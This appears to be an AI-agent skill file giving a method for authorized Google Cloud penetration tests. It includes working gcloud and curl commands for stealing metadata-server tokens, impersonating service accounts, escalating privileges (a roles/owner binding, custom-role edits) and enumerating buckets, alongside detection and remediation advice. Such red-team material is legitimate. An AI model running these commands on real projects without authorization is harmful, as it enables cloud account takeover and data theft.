---
name: godmode-gcp
description: "Google Cloud Platform offensive testing for authorized cloud red-team and pentest engagements: service-account enumeration and impersonation (iam.serviceAccounts.getAccessToken / signJwt / signBlob, implicit delegation), the actAs (iam.serviceAccounts.actAs) PassRole-equivalent, metadata-server abuse via SSRF (compute instance OAuth tokens, required Metadata-Flavor header, scope limits), IAM privilege-escalation paths (Rhino/Praetorian catalogue), Cloud Storage and resource misconfig, and project-to-folder-to-organization pivots. Covers token minting, custom-role abuse, and GuardDuty/SCC-aware safe PoC. Load when a GCP project, service account key, gcloud session, or GCE SSRF is in scope and you need to enumerate, escalate, impersonate, or pivot."
version: "1.0.0"
last_verified: "2026-12-25"
category: cloud
surface: "Google Cloud Platform (GCP) project / IAM"
severity: critical
difficulty: advanced
triggers:
  - "gcp pentest"
  - "gcp privilege escalation"
  - "service account impersonation"
  - "iam serviceaccounts actas"
  - "getaccesstoken gcp"
  - "gcp metadata server"
  - "signjwt signblob"
  - "gcs bucket misconfig"
  - "gcp org pivot"
  - "compute metadata token"
tags:
  - cloud
  - gcp
  - iam
  - service-account
  - privilege-escalation
  - metadata
mitre:
  - T1552.005
  - T1078.004
  - T1098.001
  - T1580
  - T1134
cwe:
  - CWE-269
  - CWE-266
  - CWE-918
owasp:
  - "A10:2021"
  - "A01:2021"
capec:
  - CAPEC-664
  - CAPEC-122
  - CAPEC-233
tools:
  - gcloud
  - gcp-iam-privilege-escalation
  - scoutsuite
  - gcpbucketbrute
  - cloudfox
  - google-cloud-sdk
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-cloud-privesc
  - godmode-aws
  - godmode-azure-entra
authorization: required
sources:
  - title: "Rhino Security Labs — Privilege Escalation in GCP (Part 1)"
    url: "https://rhinosecuritylabs.com/gcp/privilege-escalation-google-cloud-platform-part-1"
    kind: research
  - title: "Rhino Security Labs — GCP IAM privilege escalation (methods & tooling)"
    url: "https://rhinosecuritylabs.com/gcp/iam-privilege-escalation-gcp/"
    kind: research
  - title: "Praetorian — GCP service-account-based privilege escalation paths"
    url: "https://www.praetorian.com/blog/google-cloud-platform-gcp-service-account-based-privilege-escalation-paths/"
    kind: research
  - title: "Google Cloud — Service account impersonation docs"
    url: "https://cloud.google.com/iam/docs/service-account-impersonation"
    kind: docs
  - title: "HackTricks Cloud — GCP Pentesting"
    url: "https://cloud.hacktricks.xyz/pentesting-cloud/gcp-security"
    kind: research
  - title: "Mandiant (Google Cloud) — Cloud metadata abuse (UNC2903)"
    url: "https://cloud.google.com/blog/topics/threat-intelligence/cloud-metadata-abuse-unc2903"
    date: "2021-09"
    kind: research
  - title: "MITRE ATT&CK — Cloud Instance Metadata API (T1552.005)"
    url: "https://attack.mitre.org/techniques/T1552/005/"
    kind: standard
---

# Google Cloud Platform — Offensive Testing Methodology

GCP's IAM model centers on **service accounts** (SAs): non-human identities that resources run as and that humans can *impersonate*. Compromise in GCP is almost always a chain of impersonations: you hold some identity, you find an SA you can mint a token for (directly or by acting as it), that SA has more rights, and you repeat — potentially climbing from a single project up through folders to the whole organization. The two permissions that matter most are `iam.serviceAccounts.getAccessToken` (mint a token *as* an SA) and `iam.serviceAccounts.actAs` (GCP's `PassRole` equivalent — attach an SA to a resource you create and inherit its identity). The metadata server on every GCE instance hands out the attached SA's OAuth token, making SSRF a direct credential source.

> **Authorization:** Enumeration and impersonation are logged in Cloud Audit Logs and may trigger Security Command Center findings; privilege escalation and persistence modify the project/org. Only test within written scope and an agreed project/org boundary, prefer read-only proofs, and remove anything you create. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Identify the active identity:** `gcloud auth list`, `gcloud config list` — user vs. SA, which project.
2. **Enumerate reachable permissions and SAs:** testable permissions, SA list, who can impersonate what, custom roles.
3. **Map escalation edges:** token minting (`getAccessToken`/`signJwt`/`signBlob`/implicit delegation), `actAs` + resource create, `setIamPolicy`, custom-role edits.
4. **Impersonate / escalate** along the shortest edge to a higher-privileged SA.
5. **Pivot up the hierarchy:** project → folder → organization (org-level roles are the crown).
6. **Prove impact safely**, delete created keys/resources, report least-privilege fixes.

---

## Reconnaissance & Surface Mapping

```bash
# Who am I and where?
gcloud auth list                                   # active account (user or SA)
gcloud config list                                 # project, region
gcloud projects list                               # projects I can see
# What can THIS identity actually do on a resource? (the key question)
gcloud projects get-iam-policy <project>
gcloud iam service-accounts list --project <project>
# Test specific permissions without needing getIamPolicy:
gcloud iam list-testable-permissions //cloudresourcemanager.googleapis.com/projects/<project>
# SA keys, custom roles, org structure
gcloud iam service-accounts keys list --iam-account <sa_email>
gcloud iam roles list --project <project>          # custom roles (often over-broad)
gcloud organizations list ; gcloud resource-manager folders list --organization <id>
```

If you have an **SSRF on a GCE instance** (not creds yet), go straight to the metadata server.

Decision tree:
- **Active identity is a user** → look for SAs you can impersonate (`getAccessToken`/`actAs`), and over-broad custom roles.
- **Active identity is an SA with a key** → enumerate its roles, then chain impersonation to higher SAs.
- **On a GCE instance** → read the metadata token; its power = SA roles ∩ instance scopes.
- **Org/folder-level role visible** → that's the top of the hierarchy; prioritize it.

---

## Detection & Triage

Cloud Audit Logs record Admin Activity (always on) and, if enabled, Data Access. Impersonation (`GenerateAccessToken`), key creation, and IAM policy changes are visible; Security Command Center has findings for suspicious token generation / implicit delegation. Triage with read-only `list`/`get`/`testIamPermissions` calls before anything that writes.

---

## Exploitation

### Metadata server abuse (GCE SSRF → SA token)

Every GCE instance exposes a metadata server at `169.254.169.254` / `metadata.google.internal`. It requires the header `Metadata-Flavor: Google` (so trivial header-less SSRF fails), and returns an OAuth token for the instance's attached SA. The token's power is capped by **both** the SA's IAM roles **and** the instance's OAuth *scopes* set at launch — a broadly-scoped SA on a `cloud-platform`-scoped instance is the jackpot.

```bash
# From on-host / full-request SSRF that can set a header:
curl -s -H "Metadata-Flavor: Google" \
 "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
# Also valuable:
curl -s -H "Metadata-Flavor: Google" \
 "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes"
curl -s -H "Metadata-Flavor: Google" \
 "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true"   # startup scripts, often secrets
# Use the token:
curl -s -H "Authorization: Bearer <TOKEN>" \
 "https://cloudresourcemanager.googleapis.com/v1/projects/<project>:getIamPolicy" -X POST
```

SSRF that can only GET without custom headers is blocked by the `Metadata-Flavor` requirement (similar in spirit to AWS IMDSv2) — but many SSRF primitives *do* forward headers or allow them, so treat metadata as reachable until proven otherwise. Historically, metadata-token theft via SSRF drove real intrusions (Mandiant UNC2903).

### Service-account impersonation (the core privesc)

If your identity has token-minting permissions over a target SA, become it.

```bash
# Direct: mint an access token AS the target SA (needs roles/iam.serviceAccountTokenCreator or the perm)
gcloud auth print-access-token --impersonate-service-account=<target_sa_email>
# Or run any gcloud command as the SA:
gcloud <any-command> --impersonate-service-account=<target_sa_email>
# Mint a key for the target SA (persistent creds — gate this; prefer tokens)
gcloud iam service-accounts keys create key.json --iam-account=<target_sa_email>
```

Token-generation permissions, in order of usefulness:
- **`iam.serviceAccounts.getAccessToken`** → OAuth access token as the SA (direct impersonation).
- **`iam.serviceAccounts.signJwt`** → sign a JWT as the SA, exchange for a token (works even without `getAccessToken`).
- **`iam.serviceAccounts.signBlob`** → sign arbitrary blobs → forge tokens/assertions.
- **`iam.serviceAccounts.implicitDelegation`** → chain through an intermediate SA to a final SA's token.
- **`iam.serviceAccounts.getOpenIdToken`** → OIDC identity token for the SA.

### actAs + resource creation (PassRole-equivalent)

`iam.serviceAccounts.actAs` lets you *attach* an SA to a new resource you create; the resource then runs as that SA. Create a resource you can execute in, with a powerful SA attached, and inherit it.

```bash
# Example: create a GCE instance running AS a privileged SA, with a startup script you control
gcloud compute instances create pwn-vm \
  --service-account=<privileged_sa_email> \
  --scopes=cloud-platform \
  --metadata startup-script='#! /bin/bash
    curl -s -H "Metadata-Flavor: Google" \
      http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'
# Same idea via Cloud Functions / Cloud Run / GKE / Dataproc / Cloud Build — any service that runs as an SA
```

Rhino Security Labs and Praetorian catalogue ~dozens of such paths; most require `actAs` **plus** a create/deploy permission on a compute-capable service. One without the other is a dead end — check for both.

### IAM policy & custom-role abuse

```bash
# If you can set IAM policy on a project/SA/resource, grant yourself (or a controlled SA) more:
gcloud projects add-iam-policy-binding <project> \
  --member="serviceAccount:<my_sa>" --role="roles/owner"       # needs resourcemanager.projects.setIamPolicy (GATE)
# Over-broad CUSTOM roles are a frequent find — a role you can edit (iam.roles.update) that's widely assigned
gcloud iam roles update <role> --project <project> --add-permissions=resourcemanager.projects.setIamPolicy
```

### Cloud Storage & other misconfig

```bash
# Public / misconfigured buckets
gsutil ls -r gs://<bucket>                                     # readable?
gsutil iam get gs://<bucket>                                   # allUsers / allAuthenticatedUsers bindings?
# Enumerate likely bucket names anonymously (RhinoSecurityLabs GCPBucketBrute)
python3 gcpbucketbrute.py -k <keyword> -u                       # unauthenticated check
```

Also check Secret Manager (`gcloud secrets versions access`), Cloud SQL, and GKE workload identity.

### Project → folder → organization pivots

GCP IAM is hierarchical: roles granted at the **org** or **folder** level are inherited by all projects beneath. The endgame is an org-level role (`roles/resourcemanager.organizationAdmin`, `roles/owner` at org). Enumerate org/folder IAM policies wherever visible; an SA with folder/org bindings is a far bigger prize than a project-local one.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **SA impersonation chains** (`getAccessToken`/`signJwt`/`signBlob`/implicit delegation) | Over-granted token-creator roles | Mint tokens without a key; climb SA→SA (Rhino; Praetorian) |
| ongoing | **`actAs` + resource create** (GCE/Functions/Run/Dataproc/Cloud Build) | `actAs` plus a deploy permission | Inherit a privileged SA via a resource you run (Rhino) |
| ongoing | **Metadata token theft via SSRF** (`Metadata-Flavor` + scopes cap) | GCE workloads | Token power = SA roles ∩ instance scopes; historical UNC2903 abuse (Mandiant) |
| ongoing | **Org/folder-inherited bindings** | Hierarchical IAM | Org-level SA bindings = organization takeover; prioritize them (HackTricks Cloud) |
| ongoing | **Over-broad custom roles** editable by low-priv principals | `iam.roles.update` | Add `setIamPolicy` to a widely-assigned role (Rhino) |

Verify any CVE against the vendor advisory; GCP findings here are IAM-misconfiguration-driven, not CVE-driven.

---

## Proving Impact (Safe PoC)

- Demonstrate impersonation by printing a token for the target SA and doing one benign read (`getIamPolicy`, list a non-sensitive bucket) — don't mint long-lived keys unless required, and delete them if you do.
- For `actAs`, create one clearly-named resource, capture the inherited token, then **delete the resource**.
- For IAM/custom-role edits, add a clearly-labeled temporary binding/permission, show the elevated call, then **remove it**.
- For metadata, show the token + scopes; redact the token in the report.
- Screenshot `gcloud auth list` / token scopes and the elevated action with timestamps. List and revert everything created.

---

## Detection / Defender View

- **Cloud Audit Logs:** `GenerateAccessToken` / `SignJwt` / `SignBlob` (impersonation); `CreateServiceAccountKey` (new SA keys — rare in healthy ops); `SetIamPolicy` additions; `roles.update` on custom roles; `compute.instances.insert` with an attached SA + startup script.
- **SCC findings:** suspicious token generation, implicit delegation to a more-privileged account, anomalous IAM grants, public bucket exposure.
- **Metadata theft tell:** an instance's SA token used from an IP/resource that isn't the instance.
- **Hunt:** new SA keys without change tickets; impersonation by principals that don't normally impersonate; org/folder IAM changes; `allUsers`/`allAuthenticatedUsers` bindings; custom-role permission additions.

## Remediation

- **Least privilege on SAs:** avoid `roles/owner`/`editor`; grant granular roles; never attach broadly-scoped SAs to internet-facing compute.
- **Lock down impersonation:** restrict `serviceAccountTokenCreator`/`serviceAccountUser`/`actAs`; audit who can impersonate whom.
- **Disable/limit SA keys:** prefer short-lived impersonation tokens and Workload Identity Federation over downloaded keys; use org policy `disableServiceAccountKeyCreation`.
- **Metadata/SSRF:** set restrictive instance OAuth scopes (don't default to `cloud-platform`), fix SSRF, and use Workload Identity on GKE instead of node SAs.
- **Custom roles:** review for over-broad permissions; restrict `iam.roles.update`.
- **Hierarchy hygiene:** minimize org/folder-level grants; use org policies and VPC-SC; enable Data Access logs + SCC Premium.

## Engagement Cheatsheet

```bash
# 1. identity + project
gcloud auth list ; gcloud config list ; gcloud projects list
# 2. enumerate SAs + testable perms + custom roles
gcloud iam service-accounts list ; gcloud iam list-testable-permissions //cloudresourcemanager.googleapis.com/projects/<p>
# 3. impersonate a higher SA
gcloud auth print-access-token --impersonate-service-account=<target_sa>
# 4. actAs escalation (create resource running as privileged SA) -> grab token -> delete resource
# 5. metadata token on GCE
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# 6. pivot up to folder/org; prove impact read-only; delete keys/resources; report least-priv fixes
```

## Pitfalls & OPSEC

- A metadata token is capped by instance **scopes** *and* SA roles — a powerful SA with narrow scopes may still be limited; check scopes.
- Creating SA **keys** is persistent and audited — prefer short-lived impersonation tokens; delete any key you must create.
- `actAs` alone does nothing — you also need a create/deploy permission on a compute service.
- `signJwt`/`signBlob` can yield tokens even when `getAccessToken` is denied — don't stop at the obvious permission.
- Impersonation and key creation are logged; in stealth engagements, chain deliberately rather than spraying impersonations.
- Org/folder bindings outrank project ones — don't tunnel-vision on a single project.

## Key References

- MITRE ATT&CK T1552.005 (cloud metadata), T1078.004 (cloud accounts), T1098.001 (additional cloud creds), T1134 (token manipulation); CWE-269/266/918; OWASP A10:2021 (SSRF), A01:2021; CAPEC-664/122/233.
- Rhino Security Labs — GCP privilege escalation — https://rhinosecuritylabs.com/gcp/privilege-escalation-google-cloud-platform-part-1 and https://rhinosecuritylabs.com/gcp/iam-privilege-escalation-gcp/
- Praetorian — GCP SA-based privesc paths — https://www.praetorian.com/blog/google-cloud-platform-gcp-service-account-based-privilege-escalation-paths/
- Google Cloud — Service account impersonation — https://cloud.google.com/iam/docs/service-account-impersonation
- HackTricks Cloud — GCP — https://cloud.hacktricks.xyz/pentesting-cloud/gcp-security ; Mandiant UNC2903 — https://cloud.google.com/blog/topics/threat-intelligence/cloud-metadata-abuse-unc2903
